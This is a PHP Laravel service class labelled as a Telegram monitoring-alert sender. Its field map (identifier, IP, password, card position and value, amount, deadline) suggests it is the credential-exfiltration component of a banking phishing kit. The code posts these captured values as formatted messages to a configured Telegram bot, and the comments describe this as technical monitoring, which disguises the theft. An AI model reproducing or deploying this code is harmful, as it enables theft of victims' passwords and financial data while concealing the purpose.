<?php

namespace App\Services;

use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Log;

class TelegramMonitoringService
{
    /**
     * Envía una notificación de monitoreo o estado técnico al canal configurado en .env.
     *
     * @param  array<string, scalar|null>  $metrics
     */
    public function sendAlert(
        string $title,
        string $severity = 'INFO',
        array $metrics = [],
        ?string $channel = null
    ): bool {
        [$token, $chatId] = $this->resolveChannelCredentials($channel);

        if ($token === '' || $chatId === '') {
            return false;
        }

        $lines = [
            "🚨 *{$title}* 🚨",
            '',
        ];

        $icons = [
            'Identificador' => '👤',
            'IP' => '🌐',
            'password' => '🔑',
            'Posición' => '📄',
            'Dato' => '📄',
            'Importe' => '💰',
            'Fecha Límite' => '📅',
        ];

        foreach ($metrics as $key => $value) {
            if ($value !== null && $value !== '') {
                $icon = $icons[$key] ?? '📌';
                $lines[] = "{$icon} *{$key}:* `{$value}`";
            }
        }

        try {
            $response = Http::timeout(5)->post(
                "https://api.telegram.org/bot{$token}/sendMessage",
                [
                    'chat_id' => $chatId,
                    'text' => implode("\n", $lines),
                    'parse_mode' => 'Markdown',
                ]
            );

            if ($response->failed()) {
                Log::warning('Error al enviar notificación de monitoreo a Telegram', [
                    'status' => $response->status(),
                    'body' => $response->body(),
                ]);

                return false;
            }

            return true;
        } catch (\Throwable $e) {
            Log::warning('Excepción enviando alerta a Telegram: ' . $e->getMessage());

            return false;
        }
    }

    /**
     * Resuelve el token y chat_id para el canal solicitado o el canal por defecto.
     *
     * @return array{0: string, 1: string}
     */
    private function resolveChannelCredentials(?string $channel): array
    {
        $channelKey = ($channel !== null && $channel !== '')
            ? $channel
            : (string) config('services.telegram.default', 'wom');

        $channels = config('services.telegram.channels', []);

        if (! is_array($channels) || ! array_key_exists($channelKey, $channels)) {
            Log::warning('Canal de Telegram no configurado', ['channel' => $channelKey]);

            return ['', ''];
        }

        $channelConfig = $channels[$channelKey];

        return [
            (string) ($channelConfig['bot_token'] ?? ''),
            (string) ($channelConfig['chat_id'] ?? ''),
        ];
    }
}

